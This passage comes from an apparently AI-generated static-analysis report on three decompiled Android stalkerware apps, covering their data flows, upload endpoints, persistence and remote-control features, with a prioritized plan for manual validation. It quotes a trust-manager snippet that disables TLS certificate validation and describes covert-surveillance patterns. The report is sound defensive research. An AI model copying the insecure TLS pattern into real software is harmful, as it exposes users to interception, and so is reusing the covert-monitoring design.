* `CAPTUREVIDEO`.
* `SCREENSHOT`.
* `REBOOT`.
* `WIPE`.

**Confirmed behavior:** The application implements SMS-based remote command processing and attempts to abort the received SMS broadcast.

**Security interpretation:** This is a remote-control mechanism. Its presence does not establish that arbitrary incoming messages are successfully intercepted on every Android version.

#### 5.4 Application 3 — preliminary assessment

Cerberus presents a particularly strong combination of intrusive capabilities:

* Remote command execution.
* Persistent background operation.
* Device administration.
* Launcher concealment.
* Location collection and transmission.
* SMS and call-log collection.
* Remote audio recording and upload.
* Remote photo and video capture.

The strongest evidence comes from the direct connections between command processing, collection functions and network upload methods.

Unlike a case based only on suspicious permissions, several complete data flows can be reconstructed from the implementation.

### 6. Cross-application comparison

The applications share several monitoring capabilities, but their architectures and degree of integration differ.

#### 6.1 Comparison matrix

| Security characteristic | Sample 1: LetMeSpy | Sample 2: mSpy Lite | Sample 3: Cerberus |
| :--- | :--- | :--- | :--- |
| SMS access | Yes | Yes | Yes |
| SMS collection | Confirmed | Confirmed | On remote request |
| Call-log collection | Confirmed | Confirmed | On remote request |
| Contact collection | Not established | Confirmed | Contact lookup only established |
| Location collection | Confirmed | Confirmed | Confirmed |
| Microphone recording | Confirmed | Not established | Confirmed |
| Camera capture | Not established | Barcode functionality | Confirmed |
| Video recording | Not established | Not established | Confirmed |
| Installed-app inventory | Not established | Confirmed | Not established |
| Device identifiers | Limited evidence | Confirmed | Confirmed |
| Local data storage | SQLite | Database/DAOs | Files and preferences |
| Remote transmission | Confirmed | Strongly supported | Confirmed |
| Boot persistence | Confirmed | Confirmed | Confirmed |
| Scheduled collection | Confirmed | Confirmed | Configurable tracking |
| Remote commands | Push-based actions | Push-based lifecycle control | Extensive command system |
| Foreground notification | Optional notification | Explicit foreground notification | No foreground service established |
| Device administration | Not established | Not established | Confirmed capability |
| Launcher concealment | Hidden dial-code activation | Not established | Confirmed |
| Certificate validation bypass | Not established | Not established | Confirmed |

#### 6.2 Important differences

**Sample 1 — integrated communication monitoring**

LetMeSpy combines:

* SMS interception.
* Call-log observation.
* Location tracking.
* SQLite persistence.
* Scheduled synchronization.
* Remote audio recording.

The implementation has a relatively straightforward architecture. Its monitoring functionality is concentrated in `LMSService`, `WriterSQL`, `Sender` and the relevant collection classes.

**Sample 2 — structured monitoring platform**

mSpy Lite uses a more modular architecture.

The principal characteristics are:

* Individual sensor implementations.
* Database access objects.
* Parent/child device pairing.
* A dedicated foreground monitoring service.
* Scheduled Google Play task execution.
* A Retrofit API layer.

Its architecture supports a broad range of monitoring data, including contacts, messages, calls, locations and installed applications.

The explicitly implemented foreground notification is relevant when evaluating whether the monitoring is visible to the device user.

**Sample 3 — extensive remote device control**

Cerberus has the widest range of remote-control functions.

Its particularly significant features are:

* Remote microphone activation.
* Remote photo and video capture.
* Location tracking.
* SMS and call-log retrieval.
* Device administration.
* Launcher concealment.
* Remote device locking and wiping.
* SMS-based and push-based command processing.

Its capabilities extend beyond information collection into active device control.

#### 6.3 Relative security assessment

**Relative evidence of potentially intrusive monitoring**

1. **Cerberus**
   *Strongest evidence*
   Remote audio/video capture, device control, launcher concealment, location tracking and certificate-validation bypass.
2. **LetMeSpy**
   *Strong evidence*
   Confirmed SMS, call-log, location and audio collection, with local storage and transmission mechanisms.
3. **mSpy Lite**
   *Strong evidence*
   Broad structured monitoring and remote synchronization, with an explicit foreground notification and parent/child pairing architecture.

This ordering reflects the breadth and intrusiveness of the confirmed capabilities, not a definitive malware classification.

Sample 2 has extensive data collection, but its explicit foreground-service notification and pairing model provide relevant contextual differences. It should not be considered harmless simply because it has a more transparent architecture.

#### 6.4 Shared and unique behaviors

| Behavior | Applications |
| :--- | :--- |
| SMS monitoring | All three |
| Call-log monitoring | All three |
| Location monitoring | All three |
| Boot persistence | All three |
| Network communication | All three |
| Remote synchronization or commands | All three |
| Explicit microphone recording | Samples 1 and 3 |
| Explicit camera/video capture | Sample 3 |
| Installed-app inventory | Sample 2 |
| Explicit device administration | Sample 3 |
| Launcher concealment | Sample 3 |
| Database-driven sensor architecture | Sample 2 |
| File-based location-history mechanism | Sample 3 |

#### 6.5 Behaviors requiring particular attention

The following distinctions are important:

* Sample 1 has a direct connection between collected records and the remote sender.
* Sample 2 has the most structured sensor/database architecture, although its main synchronization method is incompletely reconstructed by JADX.
* Sample 3 has the clearest implementation of remotely initiated surveillance and device-control operations.

The presence of third-party libraries, obfuscated class names and dynamic module-loading references should not be treated as evidence of malicious intent without further investigation.

### 7. Potential sensitive data flows

This section distinguishes complete flows from incomplete or potential relationships.

#### 7.1 Consolidated source-to-sink table

| Application | Data type | Source | Processing and storage | Destination / sink | Status |
| :--- | :--- | :--- | :--- | :--- | :--- |
| LetMeSpy | SMS | `SmsIn.onReceive()` | `WriterSQL.addMsg()` | `letmespy.com/api/` | Confirmed |
| LetMeSpy | Calls | `CallOutIn.logCallLog()` | `WriterSQL.addCall()` | `letmespy.com/api/` | Confirmed |
| LetMeSpy | Location | `Locator.onLocationChanged()` | `WriterSQL.addLoc()` | `letmespy.com/api/` | Confirmed |
| LetMeSpy | Audio | `Action.runRecord()` | Local recording file | `letmespy.com/api/index.php` | Confirmed |
| mSpy Lite | Contacts | `sensor.b` | Contact model and `ContactItemDao` | `/child/send` | Potential |
| mSpy Lite | Calls | `sensor.n` | Call model and `CallItemDao` | `/child/send` | Potential |
| mSpy Lite | SMS | `sensor.r` | SMS model and `SmsItemDao` | `/child/send` | Potential |
| mSpy Lite | Location | `sensor.f` | Location model and `LocationItemDao` | `/child/send` | Potential |
| mSpy Lite | Applications | `InstalledAppsSensor` | Application model and DAO | `/child/send` | Potential |
| Cerberus | Location | `TrackService` | Location coordinates in request parameters | `sendlocation.php` | Confirmed |
| Cerberus | Location history | `TrackReceiver` | Internal track file | `sendtrack.php` | Confirmed |
| Cerberus | SMS | `Utils.viewSmsLog()` | Message text and metadata | `sendmessage.php` | Confirmed |
| Cerberus | Calls | `Utils.viewCallLog()` | Call metadata | `sendmessage.php` | Confirmed |
| Cerberus | Audio | `Utils.startAudioRecording()` | Local audio file | `sendaudiofile.php` | Confirmed |
| Cerberus | Images | `SnapPicService` | JPEG cache file | `sendpicture.php` | Confirmed |
| Cerberus | Video | `VideoService` | Local video file | `sendvideo2.php` | Confirmed |

**Interpretation of the mSpy entries:** The sources, local persistence mechanisms, sensor queues, and `/child/send` API are present. However, the relevant `DataSenderService` method contains a JADX decompilation placeholder. The exact execution sequence and serialization of each sensor category therefore require bytecode-level or manual JADX verification before treating every individual flow as fully confirmed.

#### 7.2 Important transmission endpoints

| Application | Endpoint | Purpose |
| :--- | :--- | :--- |
| LetMeSpy | `https://letmespy.com/api/` | General data submission |
| LetMeSpy | `https://letmespy.com/api/index.php` | File upload |
| mSpy Lite | `https://pipe.thd.cc/play/child/send` | Default sensor-data submission route |
| Cerberus | `https://www.cerberusapp.com/comm/sendlocation.php` | Location submission |
| Cerberus | `https://www.cerberusapp.com/comm/sendtrack.php` | Location-history submission |
| Cerberus | `https://www.cerberusapp.com/comm/sendmessage.php` | Message and log submission |
| Cerberus | `https://www.cerberusapp.com/comm/sendaudiofile.php` | Audio upload |
| Cerberus | `https://www.cerberusapp.com/comm/sendpicture.php` | Image upload |
| Cerberus | `https://www.cerberusapp.com/comm/sendvideo2.php` | Video upload |

The mSpy endpoint is the default configured address. Its base URL can be changed through application configuration.

#### 7.3 Additional network-security finding

##### CB-10 — Disabled TLS certificate validation

**Critical** | *High confidence*

* **File:** `sources/com/lsdroid/cerberus/FakeTrustManager.java`
* **Class:** `FakeTrustManager`
* **Methods:** `checkServerTrusted()`, `checkClientTrusted()`

Evidence:

```java
@Override
public void checkServerTrusted(
    X509Certificate[] chain,
    String authType
) throws CertificateException {
}
```

The implementation also returns `true` from:

```java
public boolean isServerTrusted(
    X509Certificate[] chain
) {
    return true;
}
```

This trust manager is used by `FakeSocketFactory.java` to initialize a custom TLS context.

**Confirmed behavior:** The application disables normal server-certificate validation for connections using this custom trust manager.

**Security relevance:** Although the network connections use HTTPS, this implementation does not provide the normal protection against an untrusted or impersonated server certificate. It can therefore expose communications to man-in-the-middle attacks.

This does not prove that interception actually occurred, but it is a significant weakness in the application's communication security.

#### 7.4 Encoding, encryption and obfuscation

The analysis identified:

* Base64-related methods in application and third-party code.
* Cryptographic API references in application and library classes.
* MD5 and SHA-1 usage in Cerberus authentication-related code.
* Numerous short or obfuscated class names in mSpy Lite.
* Reflection and dynamic class-loading references in Google Play Services and other libraries.

There is insufficient evidence to conclude that the three applications encrypt collected personal information before transmission.

HTTPS transport should not be confused with application-level encryption.

For Cerberus, the disabled certificate validation is a particularly important qualification: the use of HTTPS does not guarantee authenticated communication.

### 8. Most relevant findings and manual validation candidates

The following findings should be prioritized for manual inspection in JADX.

The objective is to verify the strongest relationships between sensitive-data collection, remote transmission, persistence and concealment.

#### 8.1 Prioritized shortlist

**Priority 1 — Cerberus remote surveillance**

*Critical*

* **Finding:** CB-02, CB-05 and CB-06
* **Files:**
  * `C2DMReceiver.java`
  * `CerberusService.java`
  * `Utils.java`
  * `SnapPicService.java`
  * `VideoService.java`
* **Inspect methods:**
  * `C2DMReceiver.onReceive()`
  * `CerberusService.onStartCommand()`
  * `CerberusService.recordAudio()`
  * `CerberusService.takePicture()`
  * `CerberusService.captureVideo()`
  * `Utils.startAudioRecording()`
  * `SnapPicService.SavePhotoTask.doInBackground()`
* **Verify:**
  * Whether remote commands reliably trigger recording and camera capture.
  * Whether the operations require user interaction.
  * Whether audio, image and video files are uploaded.
  * Whether capture occurs without an obvious user-facing interface.
* **Reason:** This is the strongest combination of remote control, sensitive data acquisition and external transmission.

**Priority 2 — Cerberus persistence and concealment**

*High*

* **Finding:** CB-01 and CB-07
* **Files:**
  * `BootReceiver.java`
  * `CerberusService.java`
  * `TrackReceiver.java`
* **Inspect methods:**
  * `BootReceiver.onReceive()`
  * `CerberusService.hide()`
  * `CerberusService.unhide()`
  * `TrackReceiver.onReceive()`
* **Verify:**
  * Whether boot events restore monitoring.
  * Whether the launcher component remains disabled after reboot.
  * Whether location-history collection continues independently of explicit tracking commands.
* **Reason:** These mechanisms determine how persistent and difficult to detect the monitoring functionality can be.

**Priority 3 — LetMeSpy complete exfiltration chain**

*High*

* **Finding:** LS-01, LS-02, LS-03, LS-05 and LS-06
* **Files:**
  * `SmsIn.java`
  * `CallOutIn.java`
  * `Locator.java`
  * `WriterSQL.java`
  * `Sender.java`
  * `MyIO.java`
* **Inspect methods:**
  * `SmsIn.onReceive()`
  * `CallOutIn.logCallLog()`
  * `Locator.onLocationChanged()`
  * `WriterSQL.addMsg()`
  * `Sender.sendLogs()`
  * `Sender.sendMsg()`
  * `Sender.sendCall()`
  * `Sender.sendLoc()`
  * `MyIO.PostString()`
* **Verify:**
  * Whether records are actually queued and removed after successful transmission.
  * Whether all three data types reach the same configured endpoint.
  * Whether audio recording is activated through a remote action.
  * Whether the uploaded file is actually the recording created by `Action.runRecord()`.
* **Reason:** This provides an excellent example of a reconstructable static source-to-sink analysis.

**Priority 4 — mSpy sensor synchronization**

*High*

* **Finding:** MS-07
* **Files:**
  * `DataSenderService.java`
  * `com/mspy/lite/child/c/a.java`
  * `com/mspy/lite/child/c/b.java`
  * `com/mspy/lite/child/c/d.java`
  * `com/mspy/lite/child/a/a.java`
  * `com/mspy/lite/child/a/b/b.java`
* **Inspect methods:**
  * `DataSenderService.a(com.google.android.gms.gcm.d)`
  * `DataSenderService.b()`
  * `DataSenderService.c()`
  * `DataSenderService.e()`
  * `DataSenderService.a(com.mspy.lite.child.a.b.b, int, int)`
* **Verify:**
  * The actual bytecode implementation of the incomplete task method.
  * Which DAO records are retrieved.
  * How the sensor types are serialized.
  * Whether `child/send` receives contacts, calls, SMS, location and installed-app records.
* **Reason:** This is the most important unresolved source-to-sink relationship in Sample 2.

**Priority 5 — Cerberus TLS certificate validation**

*High*

* **Finding:** CB-10
* **Files:**
  * `FakeTrustManager.java`
  * `FakeSocketFactory.java`
  * `Utils.java`
* **Inspect methods:**
  * `FakeTrustManager.checkServerTrusted()`
  * `FakeSocketFactory.createEasySSLContext()`
  * `Utils.doHttpPost()`
* **Verify:**
  * Whether all relevant remote communications use the custom trust manager.
  * Whether any additional certificate or hostname validation exists elsewhere.
  * Whether this custom configuration affects all application endpoints.
* **Reason:** It establishes whether the application has a systemic weakness in its HTTPS communication security.

**Priority 6 — mSpy sensor collection details**

*Medium*

* **Finding:** MS-01, MS-02, MS-03 and MS-04
* **Files:**
  * `sensor/b.java`
  * `sensor/n.java`
  * `sensor/r.java`
  * `sensor/u.java`
  * `sensor/f.java`
  * `sensor/i.java`
* **Verify:**
  * Contact fields and contact-status changes.
  * Call-log observer registration and incremental collection.
  * SMS/MMS retrieval and processing.
  * Location update intervals and persistence.
  * The missing MMS implementation in `sensor/i.java`.
* **Reason:** These checks establish the exact scope of the monitored information.

#### 8.2 Recommended manual inspection order

For a university project with limited manual-inspection time, I recommend prioritizing:

1. Cerberus: remote commands, microphone and camera functionality.
2. LetMeSpy: SMS/call/location collection through network transmission.
3. mSpy Lite: the incomplete synchronization method and data serialization.
4. Cerberus: boot persistence and launcher concealment.
5. Cerberus: TLS validation.

This selection provides examples of three different monitoring architectures and includes both confirmed and unresolved static-analysis findings.

### 9. Limitations of LLM-assisted static security analysis

The results must be interpreted within the limitations of JADX decompilation and LLM-assisted source-code analysis.

#### 9.1 Decompiled source-code limitations

JADX reconstructs Java-like source from DEX bytecode. The resulting source is not necessarily identical to the original application code.

Potential problems include:

* Lost variable names.
* Reconstructed control flow.
* Missing method bodies.
* Incorrect generic types.
* Incomplete exception handling.
* Difficult-to-understand anonymous classes.
* Incorrectly reconstructed switch statements.

This issue is directly observable in the archive.

59 Java files contain JADX decompilation-warning or incomplete-method markers:

| Application | Files containing such markers |
| :--- | :--- |
| LetMeSpy | 8 |
| mSpy Lite | 50 |
| Cerberus | 1 |
| **Total** | **59** |

Particularly important examples include:

* `sample_02/sources/com/mspy/lite/child/service/DataSenderService.java`
* `sample_02/sources/com/mspy/lite/child/sensor/i.java`
* `sample_03/sources/com/lsdroid/cerberus/util/Base64.java`

The incomplete synchronization method in mSpy Lite is particularly relevant because it affects the reconstruction of data transmission.

#### 9.2 False positives

A suspicious API does not necessarily indicate malicious activity.

For example:

* Camera can be used for barcode scanning.
* `TelephonyManager` can provide legitimate device information.
* `LocationManager` can support navigation or geofencing.
* `DevicePolicyManager` can be used for legitimate enterprise administration.
* Encryption can protect user information.
* Background services can support legitimate synchronization.

This is why the analysis gives greater weight to relationships between methods and data sources and sinks.

#### 9.3 False negatives

The analysis may fail to identify functionality because of:

* Reflection.
* Dynamic code loading.
* Obfuscated method names.
* Missing libraries.
* Incomplete decompilation.
* Native code.
* Runtime-generated requests.
* Server-provided configuration.
* Code paths that cannot be reconstructed statically.

An API reference search is useful, but it cannot guarantee detection of every implementation.

#### 9.4 Interprocedural data-flow limitations

Reconstructing a complete data flow across multiple classes is difficult.

For example, the mSpy architecture involves:

1. Sensor initialization.
2. Content-provider queries.
3. Data-model creation.
4. Database persistence.
5. DAO retrieval.
6. Sensor categorization.
7. Serialization.
8. Retrofit transmission.

A missing method body can prevent the analyst from proving every connection.

The same applies to applications that use reflection, asynchronous callbacks, event-driven execution or remote commands.

#### 9.5 Presence versus execution

Static analysis can establish that a method is implemented and that another method references it.

It cannot necessarily establish:

* Whether the method is reached in normal operation.
* Whether the required permission is granted.
* Whether the user has activated the relevant functionality.
* Whether a remote command is received.
* Whether a server accepts the transmitted information.
* Whether the device platform permits the requested operation.

This distinction is especially important for legacy Android applications.

#### 9.6 Absence of dynamic analysis

No APK was installed or executed.

Consequently, this investigation cannot establish:

* Actual network traffic.
* Real server responses.
* Actual background execution.
* Runtime notification visibility.
* Successful permission acquisition.
* Actual persistence across a reboot.
* Whether recording succeeds on a particular device.
* Whether the server receives and stores the uploaded data.

The conclusions therefore concern implementation capabilities and statically supported flows, not observed runtime behavior.

#### 9.7 LLM-specific limitations

LLM-assisted analysis introduces additional risks:

* Incorrect interpretation of obfuscated methods.
* Misidentification of third-party code as application functionality.
* Incorrect assumptions about method relationships.
* Missing context across large source files.
* Overlooking decompilation artifacts.
* Overstating the completeness of a data flow.
* Incorrect security-severity classification.

For this reason, the findings should not be treated as independent proof of malicious activity.

#### 9.8 Independent validation

The following tools would provide useful independent validation:

| Tool | Purpose |
| :--- | :--- |
| JADX GUI | Manual inspection and navigation between methods |
| Androguard | Independent APK/DEX analysis and metadata inspection |
| MobSF static analysis | Automated manifest, permission and code-pattern analysis |
| FlowDroid | Android-specific static taint analysis |
| Soot | Program analysis and call-graph construction |

FlowDroid would be particularly useful for validating source-to-sink relationships involving SMS, contacts, location and network communication.

The automated results should be compared with the manually reconstructed method chains rather than accepted without verification.

### 10. Archive inventory and file-by-file coverage

This section records the actual scope of the inspection. It is important to distinguish complete archive enumeration from manual semantic review of every source file.

#### 10.1 Final archive inventory

* **4,217** — File payloads successfully read

Additionally, 651 directory entries were identified, giving 4,868 total ZIP entries.

| Text-decodable files | Binary files | ZIP read errors | XML parsing errors |
| :--- | :--- | :--- | :--- |
| 3,414 | 803 | 0 | 0 |

#### 10.2 File types and distribution

| File type | Total | Analysis |
| :--- | :--- | :--- |
| Java | 2,646 | Read and keyword-indexed |
| Kotlin | 0 | Not present |
| Smali | 0 | Not present |
| XML | 734 | Read and parsed |
| KML | 20 | Read and parsed |
| PNG | 792 | Catalogued; not visually inspected |
| DEX | 3 | Binary contents read; not independently disassembled |
| APK | 3 | Binary contents read; not executed |
| RSA | 3 | Binary certificate files |
| SF | 3 | Text metadata read |
| MF | 3 | Text metadata read |
| CSS | 2 | Text read |
| JavaScript | 2 | Text read |
| HTML | 1 | Text read |
| Properties | 1 | Text read |
| Shell script | 1 | Text read |
| OGG | 2 | Binary contents read; not decoded |
| TXT | 1 | README read |

The three APKs and their DEX files were not executed. The investigation remained focused on the decompiled source and resource directories.

#### 10.3 Application-level coverage

| Application | Java | XML | PNG | Other resources |
| :--- | :--- | :--- | :--- | :--- |
| `sample_01` | 750 | 90 | 103 | DEX, APK, signatures |
| `sample_02` | 1,852 | 537 | 678 | 20 KML, CSS, JS, HTML, properties, DEX, APK, OGG, signatures |
| `sample_03` | 44 | 107 | 11 | Shell script, DEX, APK, OGG, signatures |

#### 10.4 File coverage classification

| Application | File group | Analyzed? | Security relevance |
| :--- | :--- | :--- | :--- |
| Sample 1 | All 750 Java files | Automated content-wide scan; selected classes manually traced | High |
| Sample 1 | Manifest | Fully inspected | High |
| Sample 1 | 90 XML resources | Parsed; selected resource structures inspected | Supporting |
| Sample 1 | 103 PNG resources | Catalogued | Undetermined visually |
| Sample 1 | DEX/APK/signatures | Binary-read only | Not semantically analyzed |
| Sample 2 | All 1,852 Java files | Automated content-wide scan; selected classes manually traced | High |
| Sample 2 | Manifest | Fully inspected | High |
| Sample 2 | 537 XML resources | Parsed; selected structures inspected | Supporting |
| Sample 2 | 20 KML resources | Content inspected and parsed | Primarily third-party map examples |
| Sample 2 | CSS/JS/HTML/properties | Text inspected | Supporting |
| Sample 2 | 678 PNG resources | Catalogued | Undetermined visually |
| Sample 2 | DEX/APK/OGG/signatures | Binary-read only | Not semantically analyzed |
| Sample 3 | All 44 Java files | Automated content-wide scan; selected classes manually traced | High |
| Sample 3 | Manifest | Fully inspected | High |
| Sample 3 | 107 XML resources | Parsed; device-admin policy inspected | High for selected resources |
| Sample 3 | Shell script | Inspected | Recovery/backup functionality |
| Sample 3 | 11 PNG resources | Catalogued | Undetermined visually |
| Sample 3 | DEX/APK/OGG/signatures | Binary-read only | Not semantically analyzed |

#### 10.5 Missing, unreadable and incomplete material

**Unreadable files:** None encountered during archive reading.

**Invalid XML:** None among the 734 XML files.

**Incomplete decompilation:** 59 Java files contain JADX-generated incomplete-method or decompilation-warning markers.

The most relevant incomplete areas include the mSpy data-sending method and its MMS sensor.

**Unusually large files:**

| File | Size | Observation |
| :--- | :--- | :--- |
| Sample 2 APK | 5.16 MB | Original APK |
| Sample 2 DEX | 3.43 MB | Compiled bytecode |
| Sample 1 DEX | 1.85 MB | Compiled bytecode |
| Sample 1 Google internal Java class | 572 KB | Large third-party decompiled class |
| Sample 2 `RecyclerView.java` | 182 KB | Large support-library class |
| Sample 2 `public.xml` | 163 KB | Resource identifier inventory |
| Sample 2 `MANIFEST.MF` | 107 KB | Signing/resource metadata |

Large files were not automatically considered suspicious.

#### 10.6 Important resource observations

The mSpy KML files are principally map-library demonstration resources. Their examples include geographical coordinates, sample placemarks and map overlays.

The Cerberus shell script:

```text
sample_03/resources/assets/95-cerberus.sh
```

contains recovery backup and restoration logic referencing:

* `app/Cerberus.apk`
* `etc/cerberus_conf.xml`

It appears to be a recovery integration script. Its presence alone does not establish that the application obtained root privileges or installed itself as a system application.

#### 10.7 Coverage qualification

**Partial semantic coverage**

All 4,217 file payloads were read and catalogued, and all decodable text files were available for content indexing.

However, I have not manually reconstructed every method in all 2,646 Java files, visually inspected all 792 images, or independently disassembled all three DEX binaries.

Accordingly, this report provides:

* Complete archive enumeration.
* Complete Java-file keyword indexing.
* Complete XML parsing.
* Detailed manual tracing of the principal security-relevant implementations.
* Grouped coverage records for other resources.
* Explicit identification of incomplete and unexamined material.

It would be inaccurate to describe this as a completed line-by-line semantic review of all 2,646 Java files. That remaining work should be treated as a separate validation stage.

### 11. Conclusions

The static investigation identified substantial evidence of sensitive-data collection and remote monitoring functionality in all three applications.

The findings demonstrate different levels of functionality and architectural complexity.

LetMeSpy contains a relatively direct monitoring pipeline. SMS messages, call records and location coordinates are collected, stored locally and submitted to a remote endpoint. Its audio-recording implementation provides an additional sensitive capability.

mSpy Lite implements a structured monitoring architecture based on sensors, database access objects, a foreground service and scheduled synchronization. Its source code supports contact, SMS, call-log, location and installed-application collection. The precise transmission sequence requires further verification because of incomplete JADX output.

Cerberus presents the broadest and most intrusive collection of capabilities. Its code connects remote commands with location tracking, audio recording, camera capture, video recording, SMS/call-log retrieval, device administration and launcher concealment. Its custom TLS trust manager also disables normal certificate validation.

The most important distinction is that these conclusions are based on implementation evidence, rather than permissions alone.

The analysis does not establish that any particular installation was used without consent, that a server actually received collected information, or that any application was used for criminal surveillance.

Nevertheless, the available source code provides sufficient evidence to classify all three applications as requiring security and privacy scrutiny, with Cerberus presenting the strongest evidence of potentially covert and intrusive monitoring.

### A. Findings summary

The following table consolidates the most important findings.

| ID | Application | Finding | Severity | Confidence |
| :--- | :--- | :--- | :--- | :--- |
| LS-01 | LetMeSpy | SMS collection and storage | High | High |
| LS-02 | LetMeSpy | Call-log monitoring | High | High |
| LS-03 | LetMeSpy | Location tracking | High | High |
| LS-04 | LetMeSpy | Periodic background monitoring | High | High |
| LS-05 | LetMeSpy | SMS, call and location transmission | Critical | High |
| LS-06 | LetMeSpy | File and audio-recording upload capability | High | High |
| MS-01 | mSpy Lite | Contact collection | High | High |
| MS-02 | mSpy Lite | Call-log collection | High | High |
| MS-03 | mSpy Lite | SMS/MMS collection | High | High for SMS; Medium for MMS |
| MS-04 | mSpy Lite | Periodic location tracking | High | High |
| MS-05 | mSpy Lite | Device identifiers and app inventory | Medium | High |
| MS-06 | mSpy Lite | Persistent foreground monitoring | High | High |
| MS-07 | mSpy Lite | Scheduled remote synchronization | High | Medium |
| CB-01 | Cerberus | Boot persistence | High | High |
| CB-02 | Cerberus | Remote command execution | Critical | High |
| CB-03 | Cerberus | Continuous location tracking | Critical | High |
| CB-04 | Cerberus | SMS and call-log transmission | Critical | High |
| CB-05 | Cerberus | Remote audio recording and upload | Critical | High |
| CB-06 | Cerberus | Remote photo/video capture and upload | Critical | High |
| CB-07 | Cerberus | Launcher concealment | High | High |
| CB-08 | Cerberus | Device administration and failed-unlock monitoring | High | High |
| CB-09 | Cerberus | SMS-based remote command processing | High | High |
| CB-10 | Cerberus | Disabled TLS certificate validation | Critical | High |

*Severity describes the potential security impact of the implemented capability, not proof of malicious intent.*

### B. Manual validation shortlist

For the next phase of the university project, I recommend retaining these six investigations:

| Priority | Application | Finding | Main objective |
| :--- | :--- | :--- | :--- |
| 1 | Cerberus | CB-02, CB-05, CB-06 | Verify remote commands and covert audio/video capture |
| 2 | Cerberus | CB-01, CB-07 | Verify persistence and concealment |
| 3 | LetMeSpy | LS-01, LS-02, LS-03, LS-05 | Verify complete sensitive-data transmission chains |
| 4 | mSpy Lite | MS-07 | Reconstruct the incomplete synchronization method |
| 5 | Cerberus | CB-10 | Verify the scope of disabled certificate validation |
| 6 | mSpy Lite | MS-01, MS-02, MS-03, MS-04 | Verify collection scope and sensor implementation |

These six candidates provide a balanced investigation across the three applications.

They also allow comparison between:

* Direct source-to-sink data flows.
* Sensor-based monitoring architectures.
* Remote command execution.
* Persistence and concealment.
* Network security weaknesses.

### C. Reproducibility information

| Parameter | Recorded value |
| :--- | :--- |
| Model | GPT-6 |
| Analysis date | 4 December 2026 |
| Input archive | `stalkerware_samples_2026-decompiled.zip` |
| Archive entries | 4,868 |
| File payloads read | 4,217 |
| Applications | 3 |
| Java source files | 2,646 |
| XML resources | 734 |
| Kotlin files | 0 |
| Smali files | 0 |
| ZIP read errors | 0 |
| XML parsing errors | 0 |
| JADX-incomplete Java files | 59 |
| Dynamic analysis | Not performed |
| APK execution | Not performed |
| External malware databases | Not consulted |
| Web research | Not used |

**Prompt used:** The complete user-provided instruction, LLM-Assisted Static Security Analysis of Android Applications, including its requirements for archive inspection, manifest analysis, sensitive data sources, suspicious behaviors, source-to-sink reconstruction, evidence classification, cross-application comparison and manual validation.

**Analysis tools and techniques:**

* ZIP archive enumeration and integrity checking.
* File-type identification and content decoding.
* SHA-256 file inventory.
* XML parsing.
* Whole-source keyword indexing.
* Manifest permission and component extraction.
* Manual examination of security-relevant Java classes.
* Interprocedural tracing of selected collection, storage and transmission methods.
* Identification of JADX decompilation warnings.

**Finding classification criteria:**

* **Confirmed:** The inspected implementation directly supports the described operation or source-to-sink relationship.
* **Potential:** The implementation suggests the behavior, but an incomplete method or unresolved relationship prevents full confirmation.
* **Inconclusive:** The available evidence does not establish whether the behavior occurs or how it operates.

Severity and confidence were evaluated separately.

### Final assessment

**Archive successfully inspected** | *Further manual validation required*

The most valuable result for your project is the identification of three different monitoring architectures and several traceable sensitive-data flows.

I would use Cerberus as the primary case study, LetMeSpy as the source-to-sink data-flow case study, and mSpy Lite as the modular sensor-based monitoring case study.

One important recommendation: before presenting the findings as final experimental results, manually validate the six shortlisted investigations, particularly the mSpy synchronization method and Cerberus's camera/audio capture and TLS implementation.